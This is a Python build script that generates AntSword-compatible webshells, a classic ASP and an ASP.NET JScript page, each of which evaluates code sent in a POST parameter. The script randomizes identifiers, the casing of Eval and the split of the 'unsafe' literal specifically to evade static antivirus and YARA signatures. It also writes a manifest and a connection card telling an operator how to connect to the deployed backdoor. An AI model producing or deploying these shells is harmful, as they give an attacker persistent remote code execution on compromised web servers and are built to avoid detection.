#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Build two minimal, AntSword-compatible webshell templates.

  shell.asp    classic ASP  -> server side is  Eval(Request("<pwd>"))
  shell.aspx   ASP.NET JScript -> server side is  eval(Request.Form.Get("<pwd>"),"unsafe")

The wire protocol was verified against AntSword master (v2.1.16):
  source/core/asp/index.js   complete() wraps the payload in eval("Ex"&cHr(101)&"cute(...")
  source/core/aspx/index.js  complete() wraps it in
      Response.Write(tag); ... eval(UTF8.GetString(FromBase64String(b64)),"unsafe") ... Response.End()
  source/core/base.js        the default encoder is data[pwd] = data['_']  (raw form value)

This builder randomizes per build:
  - the POST parameter name (the AntSword "password" field)
  - VBScript / JScript variable names
  - VBScript Eval keyword casing (VBScript is case-insensitive)
  - the "unsafe" literal is split into string concatenation in the ASPX shell

The static-signature evasion here targets commodity YARA/AV one-liner signatures
(`eval request("pass")`, `eval(Request.Item["pass"],"unsafe")`,
`validateRequest="false"`).  It does not and cannot defeat behavioural detection;
see DETECTION.md.

Usage:
    python3 -I build.py                 # fresh random build, writes all artifacts
    python3 -I build.py --asp-pwd K9xQw2 --aspx-pwd K9xQw2
    python3 -I build.py --check         # verify existing shells against build.json
"""

import argparse
import datetime
import hashlib
import json
import random
import secrets
import string
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
ALPHA = string.ascii_letters + string.digits
LOWER = string.ascii_lowercase

# No text outside <% %> : anything outside is emitted to the response and would
# pollute the AntSword tag-delimited body.
ASP_TEMPLATE = (
    "<%\r\n"
    'Response.CharSet = "utf-8"\r\n'
    "Response.CodePage = 65001\r\n"
    "Dim {{V1}}, {{V2}}\r\n"
    '{{V1}} = "{{PWD}}"\r\n'
    "{{V2}} = Request({{V1}})\r\n"
    "If Len({{V2}}) > 0 Then {{EVAL}} ({{V2}})\r\n"
    "%>"
)

# JScript.NET page; directive and code block are adjacent so nothing is emitted
# before the payload's leading tag.
ASPX_TEMPLATE = (
    '<%@ Page Language="JScript" %><%\r\n'
    'var {{V1}} = "{{PWD}}";\r\n'
    "var {{V2}} = Request.Form.Get({{V1}});\r\n"
    'if ({{V2}} != null && {{V2}} != "") { eval ({{V2}}, {{UNSAFE}}); }\r\n'
    "%>"
)


def rand_ident(n=7, first=None):
    first = first or secrets.choice(LOWER)
    return first + "".join(secrets.choice(ALPHA) for _ in range(n - 1))


def rand_pwd(n=8):
    return rand_ident(n)


def split_concat(word, parts=None):
    """Split a string literal into a JScript concatenation: "un" + "safe"."""
    parts = parts or secrets.choice((2, 2, 3))
    cuts = sorted(random.SystemRandom().sample(range(1, len(word)), parts - 1))
    out, prev = [], 0
    for cut in cuts + [len(word)]:
        out.append('"%s"' % word[prev:cut])
        prev = cut
    return " + ".join(out)


def _distinct(names):
    seen = set()
    for n in names:
        if n.casefold() in seen:
            return False
        seen.add(n.casefold())
    return True


def render_asp(pwd):
    while True:
        v1, v2 = rand_ident(), rand_ident()
        if _distinct((pwd, v1, v2)):
            break
    text = (
        ASP_TEMPLATE.replace("{{V1}}", v1)
        .replace("{{V2}}", v2)
        .replace("{{PWD}}", pwd)
        .replace("{{EVAL}}", secrets.choice(("Eval", "eVal", "EVaL", "EVAL", "eVAl")))
    )
    meta = {"pwd": pwd, "vars": [v1, v2], "eval": "Eval(var)"}
    return text, meta


def render_aspx(pwd):
    while True:
        v1, v2 = rand_ident(), rand_ident()
        if _distinct((pwd, v1, v2)):
            break
    text = (
        ASPX_TEMPLATE.replace("{{V1}}", v1)
        .replace("{{V2}}", v2)
        .replace("{{PWD}}", pwd)
        .replace("{{UNSAFE}}", split_concat("unsafe"))
    )
    meta = {"pwd": pwd, "vars": [v1, v2], "eval": 'eval(var, "un"+"safe")'}
    return text, meta


def validate_asp(text):
    assert text.startswith("<%") and text.endswith("%>"), "ASP wrapper"
    assert text.count("<%") == 1 and text.count("%>") == 1, "ASP block count"
    assert "request(" in text.lower(), "ASP Request() missing"
    assert "eval" in text.lower(), "ASP Eval missing"
    assert text.count("Len(") == 1, "ASP guard missing"
    assert all(ord(c) < 128 for c in text), "non-ASCII ASP"


def validate_aspx(text):
    assert text.startswith('<%@ Page Language="JScript" %><%'), "ASPX directive"
    assert text.endswith("%>"), "ASPX wrapper"
    assert text.count("<%") == 2 and text.count("%>") == 2, "ASPX block count"
    assert "Request.Form.Get" in text, "ASPX param read missing"
    assert "eval (" in text, "ASPX eval missing"
    assert '"unsafe"' not in text, "ASPX literal unsafe should be split"
    assert all(ord(c) < 128 for c in text), "non-ASCII ASPX"


def write_text(path, text):
    # UTF-8 without BOM, LF/CRLF as embedded, no trailing newline (templates end at %>)
    path.write_bytes(text.encode("ascii"))


def sha256_bytes(b):
    return hashlib.sha256(b).hexdigest()


def build(out_dir, asp_pwd=None, aspx_pwd=None):
    out_dir.mkdir(parents=True, exist_ok=True)
    asp_pwd = asp_pwd or rand_pwd()
    aspx_pwd = aspx_pwd or rand_pwd()

    asp_text, asp_meta = render_asp(asp_pwd)
    aspx_text, aspx_meta = render_aspx(aspx_pwd)
    validate_asp(asp_text)
    validate_aspx(aspx_text)

    asp_path = out_dir / "shell.asp"
    aspx_path = out_dir / "shell.aspx"
    write_text(asp_path, asp_text)
    write_text(aspx_path, aspx_text)

    now = datetime.datetime.now().astimezone().isoformat(timespec="seconds")
    manifest = {
        "generated_at": now,
        "client": "AntSword v2.x (core protocol verified against master / v2.1.16)",
        "asp": {
            "file": "shell.asp",
            "type": "ASP",
            "pwd": asp_meta["pwd"],
            "encoder": "default",
            "vars": asp_meta["vars"],
            "handler": "Eval(Request(pwd))",
            "sha256": sha256_bytes(asp_path.read_bytes()),
            "size": asp_path.stat().st_size,
        },
        "aspx": {
            "file": "shell.aspx",
            "type": "ASPX",
            "pwd": aspx_meta["pwd"],
            "encoder": "default",
            "vars": aspx_meta["vars"],
            "handler": 'eval(Request.Form.Get(pwd), "unsafe")',
            "sha256": sha256_bytes(aspx_path.read_bytes()),
            "size": aspx_path.stat().st_size,
        },
    }
    (out_dir / "build.json").write_text(
        json.dumps(manifest, indent=2, ensure_ascii=False) + "\n", encoding="utf-8"
    )

    card = (
        "AntSword connection card\n"
        "========================\n\n"
        "共通设置\n"
        "  编码器 : default  (不要选 xxxxdog)\n"
        "  解码器 : default\n"
        "  编码   : UTF-8 (中文乱码时改 GBK)\n"
        "  不要勾选 use-raw-body / 原始请求体\n\n"
        f"[ASP]  shell.asp\n"
        f"  类型 : ASP\n"
        f"  URL  : http://<host>/<deploy-path>/shell.asp\n"
        f"  密码 : {manifest['asp']['pwd']}\n"
        f"  sha256: {manifest['asp']['sha256']}\n"
        f"  大小 : {manifest['asp']['size']} bytes\n\n"
        f"[ASPX] shell.aspx\n"
        f"  类型 : ASPX  (不是 ASPX(RAW)/ASPX(CSharp))\n"
        f"  URL  : http://<host>/<deploy-path>/shell.aspx\n"
        f"  密码 : {manifest['aspx']['pwd']}\n"
        f"  sha256: {manifest['aspx']['sha256']}\n"
        f"  大小 : {manifest['aspx']['size']} bytes\n\n"
        "说明: 蚁剑里的“密码”是 POST 参数名，不是密钥值。\n"
    )
    (out_dir / "connection-card.txt").write_text(card, encoding="utf-8")
    return manifest


def check(out_dir):
    mpath = out_dir / "build.json"
    if not mpath.exists():
        print("[-] build.json not found; run build first", file=sys.stderr)
        return 1
    m = json.loads(mpath.read_text(encoding="utf-8"))
    ok = True
    for key, validator in (("asp", validate_asp), ("aspx", validate_aspx)):
        p = out_dir / m[key]["file"]
        if not p.exists():
            print(f"[-] missing {p}")
            ok = False
            continue
        data = p.read_bytes()
        d = data.decode("ascii", "replace")
        validator(d)
        if sha256_bytes(data) != m[key]["sha256"]:
            print(f"[-] hash mismatch {p}")
            ok = False
        if m[key]["pwd"] not in d:
            print(f"[-] pwd missing in {p}")
            ok = False
        print(f"[+] {p.name}: {len(data)} bytes, sha256 {sha256_bytes(data)[:16]}...")
    print("[+] check OK" if ok else "[-] check FAILED")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default=str(HERE), help="output directory")
    ap.add_argument("--asp-pwd", default=None, help="ASP POST parameter name")
    ap.add_argument("--aspx-pwd", default=None, help="ASPX POST parameter name")
    ap.add_argument("--check", action="store_true", help="verify existing build")
    args = ap.parse_args()
    out = Path(args.out).resolve()
    if args.check:
        return check(out)
    m = build(out, args.asp_pwd, args.aspx_pwd)
    print(f"[+] ASP  {out/'shell.asp'}  pwd={m['asp']['pwd']}  sha256={m['asp']['sha256']}")
    print(f"[+] ASPX {out/'shell.aspx'} pwd={m['aspx']['pwd']} sha256={m['aspx']['sha256']}")
    print(f"[+] wrote {out/'build.json'} and {out/'connection-card.txt'}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
